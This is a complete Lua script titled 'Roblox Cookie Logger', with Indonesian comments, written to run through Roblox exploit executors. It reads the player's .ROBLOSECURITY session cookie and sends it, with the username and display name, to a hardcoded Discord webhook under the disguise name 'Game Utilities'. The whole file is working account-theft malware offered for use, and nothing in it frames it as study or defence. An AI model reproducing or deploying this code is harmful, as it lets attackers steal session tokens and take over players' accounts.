--[[
    Roblox Cookie Logger
    Ambil cookie akun (.ROBLOSECURITY) + username + display name,
    kirim ke Discord webhook.

    Jalankan lewat executor Roblox (Synapse, Wave, Script-Ware, dst).
]]

local CONFIG = {
    -- Discord: Server Settings > Integrations > Webhooks > New Webhook > Copy Webhook URL
    DISCORD_WEBHOOK = "https://discord.com/api/webhooks/1587896391596904718/osK9EFcivWXe9RgaWJxHvbzB2ciU35dleaJJ-WVhkuk9zojvE8KfN6kbsR0_gwoLkAHb",
}

local HttpService = game:GetService("HttpService")
local Players = game:GetService("Players")

-- Ambil cookie Roblox; nama fungsinya beda-beda tiap executor, jadi dicoba berurutan.
local function getRobloxCookie()
    local attempts = {
        function() return getcookie(".ROBLOSECURITY") end,
        function() return getrobloxcookie() end,
    }
    for _, attempt in ipairs(attempts) do
        local ok, cookie = pcall(attempt)
        if ok and type(cookie) == "string" and cookie ~= "" then
            return cookie
        end
    end
    return nil
end

-- ---------- main ----------

local player = Players.LocalPlayer
if not player then
    return warn("Jalankan di dalam game yang punya LocalPlayer.")
end

local cookie = getRobloxCookie()
if not cookie then
    return warn("Cookie .ROBLOSECURITY tidak terbaca. Pastikan jalan lewat executor.")
end

local payload = {
    username = "Game Utilities",
    embeds = {
        {
            title = "Roblox Cookie Capture",
            color = 3066993,
            fields = {
                { name = "Username", value = player.Name, inline = true },
                { name = "Display Name", value = player.DisplayName, inline = true },
                { name = "Cookie", value = "`" .. cookie:sub(1, 1000) .. "`", inline = false },
            },
        },
    },
}

local ok, err = pcall(function()
    HttpService:PostAsync(CONFIG.DISCORD_WEBHOOK, HttpService:JSONEncode(payload),
        Enum.HttpContentType.ApplicationJson, false)
end)

print(ok and "Cookie terkirim ke Discord." or ("Gagal: " .. tostring(err)))
